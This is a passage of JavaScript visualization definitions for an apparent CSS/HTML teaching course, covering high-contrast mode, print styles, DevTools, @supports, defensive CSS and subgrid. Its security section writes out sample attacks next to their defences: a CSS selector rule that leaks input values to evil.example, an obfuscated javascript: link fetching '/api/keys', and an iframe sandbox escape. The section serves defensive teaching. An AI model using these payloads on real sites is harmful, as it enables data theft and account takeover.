        legend: [["lg-out", "stripped / invisible!"], ["lg-done", "lights up automatically!"]],
        build() {
            return trace([
                {
                    stage: dataGridHTML(
                        [
                            ["Author CSS Pattern", "Normal Dark Theme", "Windows High Contrast (forced-colors)"],
                            ["outline: none + box-shadow ring", "Blue glow visible", "INVISIBLE! (box-shadow stripped!)"],
                            ["outline: 2px solid transparent", "Hidden (glow shows)", "BRIGHT 2px SYSTEM FOCUS RING!"],
                            ["Borderless #1e293b card", "Subtle surface step", "INVISIBLE! (merges into Canvas!)"],
                            ["border: 1px solid transparent", "Seamless dark card", "CRISP 1px HIGH-CONTRAST BORDER!"],
                        ],
                        { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "1,2": "is-act", "2,2": "is-done", "4,2": "is-done" }
                    ),
                    note: "In <code>forced-colors: active</code>, Windows strips <code>box-shadow</code> and custom <code>background-color</code> shades, while promoting <code>transparent</code> borders/outlines to high-contrast system colors!",
                },
                {
                    stage: rowHTML("System Color Keywords", [{ t: "Canvas / CanvasText / Highlight / HighlightText / GrayText", c: "is-done" }]),
                    note: "Custom toggle thumbs and checked tracks map to <code>CanvasText</code> and <code>Highlight</code> so user-chosen yellow-on-black or green-on-black themes work automatically.",
                },
                {
                    stage: rowHTML("@media print Unclip", [{ t: ".app-shell { display: block !important; block-size: auto !important; overflow: visible !important }", c: "is-done" }]),
                    note: "Resetting <code>100dvh</code> + <code>overflow: hidden</code> shells in <code>@media print</code> prevents reports from truncating after Page 1!",
                },
                {
                    stage: rowHTML("Clean Page Breaks", [{ t: "h1..h4 { break-after: avoid } + pre, figure, tr { break-inside: avoid }", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Transparent borders/outlines make High-Contrast resilience effortless, and <code>@media print</code> unclipping prevents 1-page PDF truncation.",
                },
            ]);
        },
    };

    VIZ["q40-forced-colors-switch"] = {
        title: "Custom Toggle Switch in Windows High Contrast Mode: Invisible vs System-Color Safe",
        legend: [["lg-out", "black-on-black invisible"], ["lg-done", "crisp system borders & Highlight"]],
        options: [
            { value: "resilient", label: "Optimal: transparent Border/Outline + Highlight System Colors" },
            { value: "invisible", label: "Baseline Bug: Color-Only Track/Thumb + outline: none" },
        ],
        build(opt = "resilient") {
            if (opt === "invisible") {
                return trace([
                    {
                        stage: rowHTML("Normal Theme", [{ t: ".track { bg: #334155 } .thumb { bg: #fff } :focus { outline:none; box-shadow:... }", c: "is-act" }]),
                        note: "Looks sleek in normal dark mode, relying 100% on <code>background-color</code> and <code>box-shadow</code>.",
                    },
                    {
                        stage: rowHTML("Enable Contrast Theme", [{ t: "OS forces track bg -> Canvas (black) AND thumb bg -> Canvas (black)!", c: "is-out" }]),
                        note: "With zero borders, both track and thumb flatten into identical black <code>Canvas</code> pixels — switch vanishes completely!",
                    },
                    {
                        stage: rowHTML("Tab Focus & Toggle", [{ t: "box-shadow stripped + outline:none -> 0 focus ring & 0 checked indicator!", c: "is-out" }]),
                        note: "Low-vision keyboard user sees neither where focus is nor whether Automatic Failover is ON or OFF!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Use border: 1px solid transparent, outline: 2px solid transparent, and Highlight", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never convey interactive control boundaries, state, or focus solely via <code>background-color</code> and <code>box-shadow</code>.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Structural Edges", [{ t: ".switch-track, .switch-thumb { border: 1px solid transparent }", c: "is-done" }]),
                    note: "Step 1: Invisible in normal mode; automatically painted in crisp system foreground color under <code>forced-colors: active</code>!",
                },
                {
                    stage: rowHTML("2. Resilient Focus", [{ t: "input:focus-visible + .switch-track { outline: 2px solid transparent; box-shadow: ... }", c: "is-done" }]),
                    note: "Step 2: Normal users see the soft teal <code>box-shadow</code>; High-Contrast users get a sharp <code>2px</code> system focus ring!",
                },
                {
                    stage: rowHTML("3. Checked Semantics", [{ t: "@media (forced-colors: active) { checked track -> Highlight; thumb -> HighlightText }", c: "is-done" }]),
                    note: "Step 3: Checked state fills with the user's chosen OS <code>Highlight</code> accent color.",
                },
                {
                    stage: rowHTML("Verified", [{ t: "100% operable across Light, Dark, and all 4 Windows Contrast Themes", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Transparent structural borders and system color keywords make custom controls universally accessible.",
                },
            ]);
        },
    };

    VIZ["t41-css-security-privacy"] = {
        title: "HTML & CSS Security Boundaries: CSP, Sandbox Iframes & :visited Privacy",
        legend: [["lg-out", "attack blocked!"], ["lg-done", "enforced browser defence"]],
        build() {
            return trace([
                {
                    stage: rowHTML("1. CSS Secret Exfil", [{ t: "Untrusted input[value^='a9'] { background: url(https://evil.example?c=a9) }", c: "is-out" }]),
                    note: "Attack 1: Injected CSS attribute selectors can exfiltrate hidden DOM attribute values via outbound image requests with zero JS!",
                },
                {
                    stage: rowHTML("CSP Dual Block", [{ t: "HTTP Header: style-src 'self' 'nonce-...'; img-src 'self'; -> BLOCKED!", c: "is-done" }]),
                    note: "Defence 1: Nonce-locked <code>style-src</code> blocks unapproved styles, and strict <code>img-src 'self'</code> blocks outbound leak URLs.",
                },
                {
                    stage: rowHTML("2. Clickjacking Block", [{ t: "HTTP Header (never <meta>!): frame-ancestors 'none' -> blocks opacity:0 iframe!", c: "is-done" }]),
                    note: "Defence 2: HTTP <code>frame-ancestors 'none'</code> prevents malicious sites from framing your authenticated buttons invisibly.",
                },
                {
                    stage: rowHTML("3. :visited Privacy", [{ t: "Only solid RGB colors allowed; getComputedStyle(a).color ALWAYS returns :link color!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Validate URLs via <code>new URL()</code> allowlists, avoid same-origin <code>allow-scripts allow-same-origin</code> sandboxes, and enforce CSP via HTTP headers.",
                },
            ]);
        },
    };

    VIZ["q41-security-defences"] = {
        title: "Defeating Two Account-Takeover Flaws: Obfuscated javascript: URL & Sandbox Escape",
        legend: [["lg-out", "exploit succeeds!"], ["lg-done", "hardened allowlist & opaque sandbox"]],
        options: [
            { value: "hardened", label: "Optimal: new URL() Allowlist + Opaque sandbox='' Iframe" },
            { value: "vulnerable", label: "Baseline Bug: startsWith('javascript:') + Same-Origin Sandbox" },
        ],
        build(opt = "hardened") {
            if (opt === "vulnerable") {
                return trace([
                    {
                        stage: rowHTML("Exploit 1 Input", [{ t: "href = '\\tJavaScript:fetch(\"/api/keys\")'", c: "is-out" }]),
                        note: "Attacker prepends a leading ASCII tab <code>\\t</code> and mixes uppercase <code>JavaScript:</code>.",
                    },
                    {
                        stage: rowHTML("Blacklist Bypassed!", [{ t: "!href.startsWith('javascript:') === TRUE -> renders live XSS link!", c: "is-out" }]),
                        note: "Naive string blacklist passes, while HTML5 URL parsing strips leading whitespace/tabs and executes JS on click!",
                    },
                    {
                        stage: rowHTML("Exploit 2 Sandbox Escape", [{ t: "Same-origin <iframe sandbox='allow-scripts allow-same-origin'>", c: "is-out" }]),
                        note: "Framed script runs <code>window.frameElement.removeAttribute('sandbox')</code> and reloads unsandboxed with full session access!",
                    },
                    {
                        stage: rowHTML("verdict", [{ t: "Protocol blacklists and same-origin script+origin sandboxes are both broken", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Never blacklist bad protocols — allowlist <code>https:</code>/<code>http:</code> via <code>new URL()</code> and isolate preview origins.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. WHATWG URL Parser", [{ t: "new URL('\\tJavaScript:alert(1)') -> protocol === 'javascript:'", c: "is-act" }]),
                    note: "Step 1: Native <code>new URL()</code> normalizes control characters, whitespace, and casing identically to the browser navigation engine!",
                },
                {
                    stage: rowHTML("2. Strict Allowlist", [{ t: "protocol in ['https:', 'http:'] ? parsed.href : '#' -> neutralized to '#'!", c: "is-done" }]),
                    note: "Step 2: Anything outside <code>https:</code> or <code>http:</code> is rejected safely to <code>\"#\"</code>.",
                },
                {
                    stage: rowHTML("3. Opaque Sandbox", [{ t: "<iframe sandbox='' srcdoc='...' referrerpolicy='no-referrer'>", c: "is-done" }]),
                    note: "Step 3: Empty <code>sandbox=\"\"</code> assigns a unique opaque <code>null</code> origin and disables all script execution and form submission.",
                },
                {
                    stage: rowHTML("4. HTTP Header CSP", [{ t: "Content-Security-Policy: frame-ancestors 'none'; base-uri 'self'", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Protocol allowlisting, opaque iframe sandboxing, and HTTP-header CSP close HTML/CSS injection and framing vectors.",
                },
            ]);
        },
    };

    VIZ["t42-devtools-diagnostics"] = {
        title: "60-Second DevTools Triage Workflow: Cascade, Overlays, :hov & Paint Flashing",
        legend: [["lg-act", "inspecting signal"], ["lg-done", "root cause isolated"]],
        build() {
            return trace([
                {
                    stage: rowHTML("1. Crossed-Out Rule?", [{ t: "Elements -> Computed -> expand property -> check @layer, (A,B,C) & (i) badge!", c: "is-done" }]),
                    note: "Triage 1: Computed tab ranks every competing rule top-to-bottom and explains inactive formatting-context rules via <code>(i)</code> tooltips.",
                },
                {
                    stage: rowHTML("2. Track Misalignment?", [{ t: "Click [grid] / [subgrid] / [flex] / [container] DOM badges -> inspect track sizes", c: "is-done" }]),
                    note: "Triage 2: Multi-overlay Layout view reveals <code>1fr</code> vs <code>minmax(0, 1fr)</code> blowouts and named line numbers on canvas.",
                },
                {
                    stage: rowHTML("3. Vanishing Tooltip?", [{ t: "Styles :hov pins :hover/:focus-within (or press F8 in Sources to freeze JS blur!)", c: "is-done" }]),
                    note: "Triage 3: Pin pseudo-classes in Styles or pause JS execution with <code>F8</code> to inspect ephemeral popovers effortlessly.",
                },
                {
                    stage: rowHTML("4. Dropped Frames?", [{ t: "Rendering -> Paint flashing (0 green flashes on GPU transform!) + emulate forced-colors", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Computed cascade, persistent track overlays, <code>F8</code> freeze, Paint Flashing, and Rendering emulation eliminate CSS guesswork.",
                },
            ]);
        },
    };

    VIZ["q42-devtools-triage"] = {
        title: "Finding Ghost Mobile Overflow: Destructive border: 1px Hack vs Rect Scan + outline",
        legend: [["lg-out", "+20px false-positive mutation"], ["lg-done", "0px-impact culprit pinpoint"]],
        options: [
            { value: "clean", label: "Optimal: clientWidth Rect Scan + outline + overflow-x: clip" },
            { value: "border-bug", label: "Baseline Anti-Pattern: * { border: 1px solid red }" },
        ],
        build(opt = "clean") {
            if (opt === "border-bug") {
                return trace([
                    {
                        stage: rowHTML("Symptom", [{ t: "390px phone scrolls sideways to 442px (+52px mystery strip)", c: "is-act" }]),
                        note: "Page has a hidden <code>52px</code> horizontal overflow culprit somewhere in a 500-node DOM.",
                    },
                    {
                        stage: rowHTML("Naive Debug Rule", [{ t: "* { border: 1px solid red } -> adds +2px width to EVERY nested box!", c: "is-out" }]),
                        note: "10 nested wrappers gain <code>+20px</code> of extra border width, causing 14 innocent grids and navbars to wrap and overflow!",
                    },
                    {
                        stage: rowHTML("False Positives", [{ t: "Original layout destroyed while real decorative glow culprit stays camouflaged", c: "is-out" }]),
                        note: "Mutating box geometry during measurement invalidates the diagnosis.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Use * { outline: 1px solid ... } (0px layout!) + getBoundingClientRect().right scan", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Always debug box boundaries with zero-geometry <code>outline</code> and rect queries, never <code>border</code>.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Console Scan", [{ t: "[...$$('*')].filter(el => el.getBoundingClientRect().right > doc.clientWidth)", c: "is-act" }]),
                    note: "Step 1: One-line Console query checks every element's right edge against <code>390px</code> in 2 milliseconds.",
                },
                {
                    stage: rowHTML("2. Exact Culprit Found", [{ t: "[ { tag: 'div.hero-glow-orb', right: 442, overflowPx: +52 } ]", c: "is-done" }]),
                    note: "Step 2: Pinpoints <code>div.hero-glow-orb</code> extending <code>52px</code> past the right edge!",
                },
                {
                    stage: rowHTML("3. Non-Breaking Fix", [{ t: ".hero-section { overflow-x: clip } -> clips +52px orb while preserving sticky nav!", c: "is-done" }]),
                    note: "Step 3: <code>overflow-x: clip</code> trims the decorative glow without breaking descendant <code>position: sticky</code> elements.",
                },
                {
                    stage: rowHTML("Verified @ 390px", [{ t: "scrollWidth === clientWidth === 390px (0px horizontal scroll!)", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>getBoundingClientRect()</code> scanning finds overflow culprits in seconds with zero false positives.",
                },
            ]);
        },
    };

    VIZ["t43-supports-and-auditing"] = {
        title: "Coupled @supports Progressive Enhancement & The 57% Automated A11y Ceiling",
        legend: [["lg-done", "legible & human-verified"], ["lg-out", "uncoupled / false-100 blind spot"]],
        build() {
            return trace([
                {
                    stage: rowHTML("1. Legible Base Fallback", [{ t: ".glass-nav { background: rgb(15 23 42 / 0.96) } (>= 12:1 contrast everywhere!)", c: "is-done" }]),
                    note: "Rule 1: Base CSS outside <code>@supports</code> must stand on its own at full legibility!",
                },
                {
                    stage: rowHTML("2. Coupled @supports Gate", [{ t: "@supports (backdrop-filter: blur(14px)) { bg: 0.68 + blur }", c: "is-done" }]),
                    note: "Rule 2: Lower background alpha to <code>0.68</code> ONLY inside the positive <code>@supports</code> block that confirms <code>blur(14px)</code> works!",
                },
                {
                    stage: panesHTML([
                        { title: "Automated axe-core (~57%)", items: [{ text: "Missing alt / <label>", cls: "is-done" }, { text: "Static text contrast", cls: "is-done" }, { text: "Invalid ARIA roles / attributes", cls: "is-done" }] },
                        { title: "Manual 60s Check (Remaining 43%!)", items: [{ text: "alt='chart.png' gibberish!", cls: "is-act" }, { text: "<div onclick> missed by axe!", cls: "is-act" }, { text: "Tab order, focus loss & live speech", cls: "is-act" }] },
                    ]),
                    note: "Rule 3: Automated CI scanners catch ~30–57% of bugs; pair CI with a 30-second manual <code>Tab / Shift+Tab / Enter / Space / Escape</code> walk!",
                },
                {
                    stage: rowHTML("4. Deterministic Visual CI", [{ t: "await document.fonts.ready + animations: 'disabled' + test dark/light/200%-font", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Positive coupled <code>@supports</code>, font-settled visual snapshots, and automated + manual keyboard checks keep releases rock-solid.",
                },
            ]);
        },
    };

    VIZ["q43-supports-progressive"] = {
        title: "Frosted Navbar Degradation: Uncoupled 0.55 Alpha vs Coupled Positive @supports",
        legend: [["lg-out", "1.1:1 text-on-text collision!"], ["lg-done", ">= 8:1 legible in every mode"]],
        options: [
            { value: "coupled", label: "Optimal: 0.96 Base + Coupled @supports & reduced-transparency" },
            { value: "uncoupled", label: "Baseline Bug: Unconditional 0.55 Alpha Background" },
        ],
        build(opt = "coupled") {
            if (opt === "uncoupled") {
                return trace([
                    {
                        stage: rowHTML("Author Rule", [{ t: ".nav { background: rgb(15 23 42 / 0.55); backdrop-filter: blur(14px) }", c: "is-act" }]),
                        note: "Low <code>0.55</code> alpha is applied unconditionally outside any feature or accessibility check.",
                    },
                    {
                        stage: rowHTML("User Enables Reduce Transparency", [{ t: "OS / WebView disables backdrop-filter -> 0.55 unblurred glass remains!", c: "is-out" }]),
                        note: "When blur is unavailable or disabled for visual comfort, <code>0.55</code> semi-transparent dark slate has zero blur diffusing background text!",
                    },
                    {
                        stage: rowHTML("Scroll Collision", [{ t: "White nav links sit directly over unblurred white article headings (1.1:1 FAIL)!", c: "is-out" }]),
                        note: "Navbar text becomes unreadable visual noise whenever headings scroll underneath.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Keep 0.96 alpha outside @supports; drop to 0.68 ONLY inside @supports!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never apply a dependent low-opacity background outside the <code>@supports</code> block that activates its blur.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Solid 0.96 Fallback", [{ t: ".glass-nav { background: rgb(15 23 42 / 0.96) }", c: "is-done" }]),
                    note: "Step 1: Default surface is <code>96%</code> opaque — crisp <code>&gt; 12:1</code> readability on every browser and OS accessibility mode.",
                },
                {
                    stage: rowHTML("2. Respect OS Preference", [{ t: "@media (prefers-reduced-transparency: reduce) { bg: 0.96; no blur }", c: "is-act" }]),
                    note: "Step 2: Users who ask for less transparency get the solid <code>96%</code> surface back, through a rule placed after the <code>@supports</code> block.",
                },
                {
                    stage: rowHTML("3. Coupled @supports", [{ t: "@supports (backdrop-filter: blur(14px)) { bg: 0.68; backdrop-filter: blur(14px) }", c: "is-done" }]),
                    note: "Step 3: Alpha lowers to <code>0.68</code> if and only if the engine confirms <code>backdrop-filter: blur(14px)</code> is supported!",
                },
                {
                    stage: rowHTML("All Environments Verified", [{ t: "Modern GPU: frosted glass", c: "is-done" }, { t: "Reduced transparency / legacy: crisp 0.96 bar", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Couple mutually dependent CSS declarations together inside positive <code>@supports</code> blocks.",
                },
            ]);
        },
    };

    VIZ["t44-defensive-css"] = {
        title: "Defensive CSS Under Adversarial Content: German +40% i18n, Long Tokens & 200% Zoom",
        legend: [["lg-out", "mockup-only CSS breaks"], ["lg-done", "defensive CSS flexes cleanly"]],
        build() {
            return trace([
                {
                    stage: rowHTML("Stress 1: 200% Font Zoom", [{ t: "height: 64px CLIPS text vs min-block-size: 64px EXPANDS cleanly!", c: "is-done" }]),
                    note: "Rule 1: Replace fixed <code>height</code> on text-bearing boxes with <code>min-block-size</code> so zoomed or wrapped copy never clips.",
                },
                {
                    stage: rowHTML("Stress 2: German +40% Copy", [{ t: "space-between + gap: 0.75rem 1rem + flex-wrap: wrap -> labels never collide!", c: "is-done" }]),
                    note: "Rule 2: Always pair <code>justify-content: space-between</code> with explicit <code>gap</code> and <code>flex-wrap: wrap</code>.",
                },
                {
                    stage: rowHTML("Stress 3: 90-Char Token", [{ t: "min-inline-size: 0 + overflow-wrap: break-word -> wraps inside 320px card!", c: "is-done" }]),
                    note: "Rule 3: Combine <code>min-inline-size: 0</code> (Flex) / <code>minmax(0, 1fr)</code> (Grid) with <code>overflow-wrap: break-word</code>.",
                },
                {
                    stage: rowHTML("Stress 4: Scroll & Overlays", [{ t: "overscroll-behavior: contain + scrollbar-gutter: stable + pointer-events: none scrims", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Defensive CSS treats long tokens, missing images, localization, and zoom as normal day-one inputs rather than edge cases.",
                },
            ]);
        },
    };

    VIZ["q44-defensive-stress-test"] = {
        title: "Profile Header Stress Test: 4 Simultaneous Adversarial Inputs",
        legend: [["lg-out", "clipped / squashed / blown out"], ["lg-done", "graceful wrap & crop"]],
        options: [
            { value: "defensive", label: "Optimal: flex-wrap + gap + min-block-size + min-inline-size:0 + cover" },
            { value: "fragile", label: "Baseline: height: 72px + Unwrapped space-between" },
        ],
        build(opt = "defensive") {
            if (opt === "fragile") {
                return trace([
                    {
                        stage: rowHTML("1. Tall 600x1400 Portrait", [{ t: "<img width='48' height='48'> without object-fit:cover squashes face 2.3x!", c: "is-out" }]),
                        note: "Failure 1: Non-square user upload stretches into a distorted oval.",
                    },
                    {
                        stage: rowHTML("2. 75-Char Account Name", [{ t: "No min-width:0 or break-word -> blows card 260px past right viewport!", c: "is-out" }]),
                        note: "Failure 2: Unbroken underscore identifier refuses to wrap or shrink inside Flexbox.",
                    },
                    {
                        stage: rowHTML("3. German CTA Button", [{ t: "No gap -> name slams flush against 'Kontoeinstellungen bearbeiten' (0px gap)!", c: "is-out" }]),
                        note: "Failure 3: <code>space-between</code> without <code>gap</code> offers zero minimum separation when items fill the row.",
                    },
                    {
                        stage: rowHTML("4. 175% User Font Zoom", [{ t: "Fixed height: 72px slices bottom half of wrapped heading off!", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Mockup-only CSS collapses as soon as real user data and accessibility zoom arrive.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Resilient Avatar", [{ t: "flex-shrink: 0; aspect-ratio: 1; object-fit: cover; background: #1e293b", c: "is-done" }]),
                    note: "Step 1: Crops any portrait/landscape cleanly to 1:1 and renders a calm dark circle even if the image URL 404s!",
                },
                {
                    stage: rowHTML("2. Safe Bio Column", [{ t: "flex: 1 1 14rem; min-inline-size: 0; overflow-wrap: break-word", c: "is-done" }]),
                    note: "Step 2: 75-character unbroken service-account name wraps cleanly inside card bounds.",
                },
                {
                    stage: rowHTML("3. German CTA Wrap", [{ t: "flex-wrap: wrap; gap: 0.75rem 1rem -> maintains >= 16px separation & wraps cleanly!", c: "is-done" }]),
                    note: "Step 3: Long localized button drops neatly onto line 2 with <code>12px</code> vertical gap when narrow.",
                },
                {
                    stage: rowHTML("4. 175% Zoom Growth", [{ t: "min-block-size: 72px grows smoothly to 118px -> 0 clipped glyphs!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Six lines of defensive CSS immunize components against localization, user uploads, long tokens, and zoom.",
                },
            ]);
        },
    };

    VIZ["t45-app-shell-blueprint"] = {
        title: "End-to-End Production App Shell: Landmarks, @layer, Grid, subgrid & Top Layer",
        legend: [["lg-act", "assembling architectural layer"], ["lg-done", "verified production contract"]],
        build() {
            const W = 800, H = 220;
            const nodes = {
                html: { x: 24, y: 20, w: 230, h: 44, label: "1. HTML Landmark Spine", sub: "Skip-link + header/nav/main + status" },
                layer: { x: 284, y: 20, w: 230, h: 44, label: "2. @layer + oklch Tokens", sub: "reset->tokens->base->comp->util" },
                shell: { x: 544, y: 20, w: 230, h: 44, label: "3. 100dvh Grid Shell", sub: "240px minmax(0, 1fr) + sticky" },
                cards: { x: 140, y: 132, w: 240, h: 46, label: "4. subgrid + @container", sub: "Outer subgrid -> inner .card-body cqi" },
                top: { x: 430, y: 132, w: 240, h: 46, label: "5. Top-Layer Overlays", sub: "[popover] + anchor-scope + <dialog>" },
            };
            const edges = [
                { a: "html", b: "layer" }, { a: "layer", b: "shell" },
                { a: "shell", b: "cards" }, { a: "shell", b: "top" },
            ];
            return trace([
                {
                    stage: scene(W, H, nodes, edges, { n: { html: "n-act", layer: "n-act" }, e: { "html>layer": "e-act" } }),
                    note: "Layers 1–2: Start with skip-link + semantic landmarks in HTML and lock <code>@layer reset, tokens, base, components, utilities</code> with <code>light-dark()</code> <code>oklch</code> tokens.",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { html: "n-done", layer: "n-done", shell: "n-act" }, e: { "html>layer": "e-done", "layer>shell": "e-act" } }),
                    note: "Layer 3: Outer responsive shell upgrades at <code>@media (width &gt;= 56rem)</code> to <code>240px minmax(0, 1fr)</code> with <code>100dvh</code> sticky nav and <code>@media print</code> unclip.",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { html: "n-done", layer: "n-done", shell: "n-done", cards: "n-act" }, e: { "shell>cards": "e-act" } }),
                    note: "Layer 4: Outer <code>.metric-card</code> spans 3 <code>subgrid</code> rows while inner <code>.card-body</code> establishes <code>container-type: inline-size</code> so both work together!",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { html: "n-done", layer: "n-done", shell: "n-done", cards: "n-done", top: "n-done" }, e: { "shell>cards": "e-done", "shell>top": "e-done" } }),
                    note: "<b>Conclusion.</b> Combining semantic HTML, <code>@layer</code> tokens, <code>minmax(0, 1fr)</code> Grid, separated <code>subgrid</code>/<code>@container</code> nodes, and Top-Layer anchors produces resilient modern web apps.",
                },
            ]);
        },
    };

    VIZ["q45-app-shell-integration"] = {
        title: "Resolving the subgrid + container-type: inline-size Containment Conflict",
        legend: [["lg-out", "contain:layout cancels subgrid!"], ["lg-done", "subgrid + @container both active"]],
        options: [
            { value: "split", label: "Optimal: Outer .metric-card (subgrid) -> Inner .card-body (@container)" },
            { value: "same", label: "Baseline Bug: subgrid + container-type on Same .metric-card" },
        ],
        build(opt = "split") {
            if (opt === "same") {
                return trace([
                    {
                        stage: rowHTML("Conflicting Rule", [{ t: ".metric-card { grid-row: span 3; grid-template-rows: subgrid; container-type: inline-size }", c: "is-act" }]),
                        note: "Developer puts both <code>subgrid</code> and <code>container-type: inline-size</code> on the exact same <code>.metric-card</code> element.",
                    },
                    {
                        stage: rowHTML("Spec Invariant", [{ t: "container-type: inline-size creates an independent formatting context", c: "is-out" }]),
                        note: "An independent formatting context cannot share its parent's row tracks, so <code>subgrid</code> computes to <code>none</code>!",
                    },
                    {
                        stage: rowHTML("Visual Regression", [{ t: "grid-template-rows: subgrid falls back to normal independent tracks -> headers misalign!", c: "is-out" }]),
                        note: "Cross-card row alignment silently stops working across the entire dashboard.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Move container-type: inline-size one level inward onto .card-body!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never declare <code>subgrid</code> and <code>container-type: inline-size</code> on the exact same DOM node.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Outer Card (subgrid)", [{ t: ".metric-card { display: grid; grid-row: span 3; grid-template-rows: subgrid }", c: "is-done" }]),
                    note: "Step 1: Keep <code>.metric-card</code> free of containment so <code>&lt;header&gt;</code>, <code>.card-body</code>, and <code>&lt;footer&gt;</code> align across sibling cards!",
                },
                {
                    stage: rowHTML("2. Inner Body (@container)", [{ t: ".card-body { container: card-body / inline-size } (sits cleanly inside subgrid Row 2!)", c: "is-done" }]),
                    note: "Step 2: <code>.card-body</code> measures the card's exact inline width without disrupting outer subgrid row sharing.",
                },
                {
                    stage: rowHTML("3. Responsive Chart", [{ t: "@container card-body (inline-size >= 20rem) { .chart-layout { grid-template-columns: 1fr 120px } }", c: "is-done" }]),
                    note: "Step 3: Charts inside <code>.card-body</code> switch from vertical legend to side legend whenever the card exceeds <code>20rem</code>!",
                },
                {
                    stage: rowHTML("4. Top-Layer Card Menu", [{ t: "anchor-scope: --card-menu + popover='auto' escapes .card-body containment cleanly!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Splitting <code>subgrid</code> (outer card), <code>@container</code> (inner body), and Top-Layer <code>[popover]</code> (action menu) lets every modern CSS engine feature cooperate seamlessly.",
                },
            ]);
        },
    };

    /* ======================================================================
       ADDITIONAL QUESTION WALKTHROUGHS
       ====================================================================== */

    VIZ["q07-margin-group"] = {
        title: "Five Touching Margins Become One Gap of 50px",
        legend: [["lg-act", "margin being added to the group"], ["lg-done", "largest margin so far"], ["lg-cmp", "already in the group"]],
        build() {
            const parts = [
                [".a bottom", 30, "the bottom margin of <code>.a</code> starts the group"],
                [".empty top", 20, "<code>.empty</code> has no height, padding or border, so its top margin touches the group"],
                [".empty bottom", 20, "its bottom margin touches its own top margin: an empty box collapses through itself"],
                [".parent top", 10, "the top margin of <code>.parent</code> is next"],
                [".child top", 50, "<code>.child</code> is the first child, and <code>.parent</code> has no padding or border, so this margin joins too"],
            ];
            const frames = parts.map(([, , why], i) => {
                const seen = parts.slice(0, i + 1);
                const max = Math.max(...seen.map((p) => p[1]));
                return {
                    stage: stackHTML(
                        rowHTML("group", seen.map(([name, px], j) => ({ t: name + ": " + px + "px", c: j === i ? "is-act" : px === max ? "is-done" : "is-cmp" }))),
                        rowHTML("gap now", [{ t: "max(" + seen.map((p) => p[1]).join(", ") + ") = " + max + "px", c: "is-done" }])
                    ),
                    note: "Margin " + (i + 1) + ": " + why + ". The gap is the largest value, <code>" + max + "px</code>.",
                };
            });
            frames.push({
                stage: rowHTML("result", [{ t: "bottom of .a", c: "is-cmp" }, { t: "50px gap", c: "is-done" }, { t: "top of .parent = top of .child", c: "is-cmp" }]),
                note: "<b>Conclusion.</b> Touching margins form one group and only the largest counts: <code>50px</code>, not <code>130px</code>. With <code>display: flow-root</code> on <code>.parent</code> the last margin stays inside and the gap is <code>30px</code>.",
            });
            return frames;
        },
    };

    VIZ["q20-stale-return-value"] = {
        title: "Dialog Reuse: The Answer From Last Time Is Still There",
        legend: [["lg-act", "current step"], ["lg-out", "wrong action"], ["lg-done", "safe"]],
        options: [
            { value: "safe", label: "Optimal: reset returnValue before showModal()" },
            { value: "stale", label: "Baseline: trust returnValue" },
        ],
        build(opt = "safe") {
            const safe = opt === "safe";
            const grid = (rows) => dataGridHTML([["step", "returnValue", "effect"], ...rows], { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", [rows.length + ",0"]: "is-act", [rows.length + ",1"]: "is-act" });
            const r1 = ["open for cluster-a", '""', "dialog is visible"];
            const r2 = ["click Delete", '"delete"', "cluster-a deleted"];
            const r3 = ["open for cluster-b", safe ? '"" (reset)' : '"delete" (old)', "dialog is visible"];
            const r4 = ["press Escape", safe ? '""' : '"delete" (old)', safe ? "nothing happens" : "cluster-b deleted!"];
            return [
                { stage: grid([r1]), note: "The dialog opens for the first time. <code>returnValue</code> is an empty string." },
                { stage: grid([r1, r2]), note: "The button inside <code>&lt;form method=\"dialog\"&gt;</code> writes its <code>value</code> into <code>returnValue</code> and closes the dialog. This is correct." },
                { stage: grid([r1, r2, r3]), note: safe ? "The code sets <code>dialog.returnValue = \"\"</code> and only then calls <code>showModal()</code>. The old answer is gone." : "<code>showModal()</code> does not touch <code>returnValue</code>. The dialog is open and the property still says <code>\"delete\"</code>." },
                {
                    stage: stackHTML(grid([r1, r2, r3, r4]), rowHTML("cluster-b", [{ t: safe ? "still running" : "deleted without consent", c: safe ? "is-done" : "is-out" }])),
                    note: safe
                        ? "<b>Conclusion.</b> Escape brings no new value, so <code>returnValue</code> must be empty before each opening. Only the exact value <code>\"delete\"</code> counts as consent."
                        : "<b>Conclusion.</b> By the HTML standard, closing with Escape leaves <code>returnValue</code> as it was. The <code>close</code> handler reads the old answer and deletes the wrong cluster.",
                },
            ];
        },
    };

    VIZ["q31-accordion-close"] = {
        title: "Closing a 100px Panel: max-height Guess vs Grid Rows",
        legend: [["lg-act", "limit that is animated"], ["lg-done", "visible height"], ["lg-out", "time with no visible change"]],
        options: [
            { value: "grid", label: "Optimal: grid-template-rows 1fr to 0fr" },
            { value: "max", label: "Baseline: max-height 1000px to 0" },
        ],
        build(opt = "grid") {
            const isMax = opt === "max";
